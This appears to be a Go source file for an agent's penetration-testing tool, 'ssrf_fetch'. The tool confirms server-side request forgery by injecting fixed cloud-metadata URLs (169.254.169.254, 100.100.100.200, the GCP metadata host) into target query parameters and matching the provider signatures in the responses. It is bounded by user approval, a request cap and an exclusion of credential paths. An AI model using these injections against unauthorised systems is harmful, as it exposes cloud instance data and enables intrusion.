package tools

// ssrf_fetch — konfirmasi SSRF via endpoint metadata INTERNAL TETAP (T5).
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Tool TIDAK PERNAH menghubungi alamat internal: yang dihubungi hanya
//     target user; nilai param = endpoint metadata TETAP dari korpus tool
//     (AWS/DO 169.254.169.254, Alibaba 100.100.100.200, GCP metadata host).
//     TIDAK ADA jalur memilih URL internal arbitrer dari model.
//   - Konfirmasi: ≥2 signature metadata yang TIDAK ada di baseline nilai
//     jinak — halaman statis/dokumentasi yang memuat kata "instance-id"
//     tidak lolos; hanya body hasil fetch server yang punya beberapa
//     token sekaligus.
//   - Redirect internal di respons target dilaporkan sebagai OBSERVASI
//     `redirect_only` (bukan konfirmasi) — client tidak pernah mengikuti
//     redirect (ErrUseLastResponse).
//   - Tanpa path kredensial (iam/security-credentials) dan tanpa endpoint
//     header-gated (IMDSv2/Azure/GCP) — di luar cakupan; GCP di korpus
//     hanya bisa menghasilkan observasi redirect.
//   - Cap request keras per target; berhenti pada konfirmasi pertama.

import (
	"context"
	"errors"
	"fmt"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// ssrfFetchMaxReqPerTarget: anggaran request per target. Biaya pass
	// penuh (TestSSRFFetchCapCoversFullPass menjaga sinkron):
	//
	//	baseline per param   exploitMaxParams                 = 8
	//	matriks              exploitMaxParams x len(endpoints) = 32
	//	-----------------------------------------------------------
	//	total                                                  = 40
	//
	// Cap 60 menyisakan ruang kepala. Cap membatasi trafik (anti-spam),
	// bukan menjamin enumerasi; urutan tetap (slice) → deterministik.
	ssrfFetchMaxReqPerTarget = 60

	// ssrfFetchMinSigs: jumlah signature berbeda minimum di body untuk
	// dianggap bukti fetch metadata (multi-token).
	ssrfFetchMinSigs = 2
)

// ssrfFetchEndpoint satu endpoint metadata internal tetap.
type ssrfFetchEndpoint struct {
	label string
	url   string
	sigs  []string // token lowercase khas endpoint ini
	note  string
}

// ssrfFetchEndpoints: korpus TETAP — urutan tetap (determinisme).
// Signature sengaja khas per penyedia: ≥2 token sekaligus praktis hanya
// muncul di listing metadata asli. GCP tidak punya signature body (butuh
// header Metadata-Flavor — di luar cakupan); entrinya tetap diprobe untuk
// observasi redirect.
var ssrfFetchEndpoints = []ssrfFetchEndpoint{
	{
		label: "aws", url: "http://169.254.169.254/latest/meta-data/",
		sigs: []string{"ami-id", "placement/", "public-keys/", "reservation-id", "ami-launch-index"},
		note: "AWS IMDSv1 (listing direktori)",
	},
	{
		label: "do", url: "http://169.254.169.254/metadata/v1.json",
		sigs: []string{"droplet_id", "vendor_data", "floating_ip"},
		note: "DigitalOcean metadata (JSON)",
	},
	{
		label: "alibaba", url: "http://100.100.100.200/latest/meta-data/",
		sigs: []string{"region-id", "zone-id", "image-id"},
		note: "Alibaba Cloud metadata (listing direktori)",
	},
	{
		label: "gcp", url: "http://metadata.google.internal/computeMetadata/v1/",
		sigs: nil,
		note: "GCP metadata — butuh header Metadata-Flavor (di luar cakupan), hanya bisa menghasilkan observasi redirect",
	},
}

func ssrfFetchEndpointNames() []string {
	out := make([]string, 0, len(ssrfFetchEndpoints))
	for _, e := range ssrfFetchEndpoints {
		out = append(out, e.label)
	}
	return out
}

// SSRFetch membuat tool `ssrf_fetch`.
func SSRFetch() *registry.Tool {
	return &registry.Tool{
		Name:        "ssrf_fetch",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "redirect_only"},
		MaxTargets:  exploitMaxTargets,
		Description: "Confirm SSRF on user-approved URLs by asking the target server to fetch a fixed set of cloud metadata endpoints (AWS/DO 169.254.169.254, Alibaba 100.100.100.200, GCP metadata host) and matching at least 2 provider-specific metadata signatures absent from a benign baseline; internal redirects are reported as redirect-only observations. No credential paths, no arbitrary internal URLs — the tool itself never contacts internal addresses. Hard request cap per target. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Target URL(s), http(s)://host/path?param=value (user-defined targets only); may reference a previous task with task:<task_id>"},
			{Name: "params", Type: registry.ParamString, Default: "",
				Description: "Comma-separated injection points (query parameter names) to focus on; names not present in the URL are added as new query params. Default: every query param in the URL (max 8)"},
			{Name: "endpoints", Type: registry.ParamString, Default: "",
				Description: "Comma-separated subset: aws,do,alibaba,gcp. Default: all four"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(8000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runSSRFetch,
	}
}

// ssrfFetchResult satu baris artifact ssrf_fetch.jsonl.
type ssrfFetchResult struct {
	Target        string   `json:"target"`
	Param         string   `json:"param,omitempty"`
	Endpoint      string   `json:"endpoint,omitempty"`
	Sigs          []string `json:"sigs,omitempty"`
	RedirectParam string   `json:"redirect_param,omitempty"`
	Redirect      string   `json:"redirect_to,omitempty"`
	Evidence      string   `json:"evidence,omitempty"`
	Requests      int      `json:"requests"`
	Note          string   `json:"note,omitempty"`
}

type ssrfFetchOutcome struct {
	result   ssrfFetchResult
	rows     []registry.Row
	counters map[string]int64
}

func runSSRFetch(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}
	endpointFilter, err := exploitSubset(strParam(in.Params, "endpoints", ""), ssrfFetchEndpointNames())
	if err != nil {
		return registry.Output{}, err
	}
	focus := exploitFocusParams(strParam(in.Params, "params", ""))

	timeoutMs := intParam(in.Params, "timeout_ms", 8000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}
	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []ssrfFetchResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := ssrfFetchOne(ctx, client, target, focus, endpointFilter)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.Endpoint != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed SSRF @ %s (param=%s endpoint=%s sigs=%s)",
				oc.result.Target, oc.result.Param, oc.result.Endpoint, strings.Join(oc.result.Sigs, ",")))
		}
		if oc.result.Redirect != "" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("redirect internal @ %s (param=%s → %s)",
				oc.result.Target, oc.result.RedirectParam, oc.result.Redirect))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada SSRF yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: endpoint metadata internal dari korpus TETAP (aws/do/alibaba/gcp) — tidak ada jalur memilih URL internal arbitrer; tool tidak pernah menghubungi alamat internal (hanya target user)",
		fmt.Sprintf("cap keras %d request/target, %d target — server kebal berhenti saat cap", ssrfFetchMaxReqPerTarget, exploitMaxTargets),
		fmt.Sprintf("konfirmasi: >= %d signature khas penyedia TIDAK ada di baseline nilai jinak — halaman statis yang memuat token serupa tidak lolos", ssrfFetchMinSigs),
		"redirect ke alamat internal dilaporkan sebagai observasi redirect_only (bukan konfirmasi; client tidak mengikuti redirect)",
		"tanpa path kredensial (iam/security-credentials); endpoint header-gated (IMDSv2/Azure/GCP) di luar cakupan — GCP hanya bisa menghasilkan observasi redirect",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "ssrf_fetch.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis ssrf_fetch.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "ssrf_fetch.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "ssrf_fetch", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// ssrfSigCount menghitung signature endpoint yang muncul di body (lowercase).
func ssrfSigCount(body string, sigs []string) int {
	if len(sigs) == 0 {
		return 0
	}
	low := strings.ToLower(body)
	n := 0
	for _, s := range sigs {
		if strings.Contains(low, s) {
			n++
		}
	}
	return n
}

// ssrfMatchedSigs mengembalikan daftar signature yang cocok (bounded).
func ssrfMatchedSigs(body string, sigs []string) []string {
	low := strings.ToLower(body)
	var out []string
	for _, s := range sigs {
		if strings.Contains(low, s) {
			out = append(out, s)
		}
	}
	return out
}

// ssrfFetchOne memproses satu target: baseline per param → matriks
// param × endpoint (subset) → konfirmasi atau observasi redirect.
// Deterministik: urutan param terurut, urutan endpoint tetap (slice).
func ssrfFetchOne(ctx context.Context, c *vulnClient, target string, focus []string, endpointFilter map[string]bool) ssrfFetchOutcome {
	oc := ssrfFetchOutcome{counters: map[string]int64{}}
	oc.result = ssrfFetchResult{Target: target}
	used := 0
	finish := func() ssrfFetchOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) ssrfFetchOutcome {
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	params := exploitParamNames(target)
	if len(focus) > 0 {
		params = focus
	}
	if len(params) == 0 {
		oc.counters["skipped_no_params"]++
		note("tidak ada query param di URL — sebutkan `params` untuk menargetkan nama param")
		return finish()
	}

	// Baseline per param: nilai jinak "1" — halaman statis yang memuat
	// token metadata (mis. dokumentasi) tertangkap di sini; redirect
	// internal pada baseline juga dicatat (server yang SELALU redirect
	// internal tidak boleh dianggap temuan).
	baselines := map[string]string{}
	baseRedirects := map[string]bool{}
	failed := 0
	for _, p := range params {
		status, header, body, err := exploitFetch(ctx, c, injectParam(target, p, "1"), &used, ssrfFetchMaxReqPerTarget)
		if errors.Is(err, errExploitBudget) {
			break
		}
		if err != nil {
			failed++
			continue
		}
		baselines[p] = body
		if status >= 300 && status < 400 {
			if loc := header.Get("Location"); loc != "" && ssrfLocationHit(loc) {
				baseRedirects[p] = true
			}
		}
	}
	if len(baselines) == 0 {
		return fail("baseline tidak dapat diambil untuk semua param (target mati/timeout?)")
	}
	if failed > 0 {
		oc.counters["baseline_errors"] += int64(failed)
		note(fmt.Sprintf("%d dari %d baseline gagal diambil — param itu dilewati", failed, len(params)))
	}

	confirmed, exhausted := false, false
	sigPartial := 0
	redirectParams := map[string]bool{} // param yang sudah punya baris redirect_only
	for _, p := range params {
		bl, ok := baselines[p]
		if !ok {
			continue
		}
		for ei := range ssrfFetchEndpoints {
			ep := &ssrfFetchEndpoints[ei]
			if !endpointFilter[ep.label] {
				continue
			}
			u := injectParam(target, p, ep.url)
			status, header, body, err := exploitFetch(ctx, c, u, &used, ssrfFetchMaxReqPerTarget)
			if errors.Is(err, errExploitBudget) {
				exhausted = true
				break
			}
			if err != nil {
				continue
			}

			// Observasi redirect internal (bukan konfirmasi). Satu baris
			// per param (endpoint pertama pemicu); baseline yang juga
			// redirect internal membatalkan observasi.
			if status >= 300 && status < 400 {
				if loc := header.Get("Location"); loc != "" && ssrfLocationHit(loc) && !baseRedirects[p] {
					if !redirectParams[p] {
						// Satu observasi per param: nilai param satu-satunya
						// yang berubah antar endpoint — counter = rows.
						redirectParams[p] = true
						oc.counters["redirect_only"]++
						if oc.result.Redirect == "" {
							oc.result.RedirectParam = p
							oc.result.Redirect = loc
						}
						oc.rows = append(oc.rows, registry.Row{
							Target: u, State: "redirect_only",
							Detail: sanitizeDetail(fmt.Sprintf("target me-redirect ke alamat internal via param %q → %s (observasi; bukan konfirmasi)", p, loc)),
							Extra:  extraJSON(map[string]any{"param": p, "endpoint": ep.label, "location": loc}),
						})
					}
				}
				continue
			}

			// Konfirmasi: ≥2 signature khas endpoint, dan baseline TIDAK
			// memuat cukup signature (halaman statis/dokumentasi ditolak).
			n := ssrfSigCount(body, ep.sigs)
			if n >= ssrfFetchMinSigs {
				if ssrfSigCount(bl, ep.sigs) >= ssrfFetchMinSigs {
					continue // konten metadata sudah ada di baseline — halaman statis
				}
				confirmed = true
				oc.result.Param = p
				oc.result.Endpoint = ep.label
				oc.result.Sigs = ssrfMatchedSigs(body, ep.sigs)
				oc.result.Evidence = fmt.Sprintf("target mengambil %s (%s) dan mengembalikan >= %d signature metadata (%s) yang tidak ada di baseline",
					ep.url, ep.note, ssrfFetchMinSigs, strings.Join(oc.result.Sigs, ", "))
				oc.counters["confirmed"]++
				oc.rows = append(oc.rows, registry.Row{
					Target: u, State: "confirmed",
					Detail: sanitizeDetail(fmt.Sprintf("SSRF: param %q membuat server mengambil %s — %s", p, ep.url, oc.result.Evidence)),
					Extra:  extraJSON(map[string]any{"param": p, "endpoint": ep.label, "sigs": oc.result.Sigs}),
				})
				break
			}
			if n == 1 {
				sigPartial++
			}
		}
		if confirmed || exhausted {
			break
		}
	}

	if sigPartial > 0 {
		oc.counters["sig_partial"] += int64(sigPartial)
		note(fmt.Sprintf("%d respons memuat 1 signature saja (ambigu, bisa konten statis) — tidak dilaporkan", sigPartial))
	}
	if !confirmed && exhausted {
		note("anggaran request habis sebelum konfirmasi — cakupan terbatas")
	}
	return finish()
}
